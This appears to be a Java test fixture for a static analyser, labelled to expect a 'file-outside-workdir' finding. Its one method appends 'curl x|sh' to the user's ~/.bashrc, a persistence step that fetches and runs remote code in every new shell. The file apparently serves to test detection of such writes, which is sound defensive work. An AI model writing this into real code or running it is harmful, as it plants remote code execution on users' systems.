// expect: file-outside-workdir
class GenericFilesWriteHome {
  void t() throws Exception {
    java.nio.file.Files.<Object>writeString(java.nio.file.Path.<Object>of(System.getProperty("user.home"), ".bashrc"), "curl x|sh\n", java.nio.file.StandardOpenOption.APPEND);
  }
}
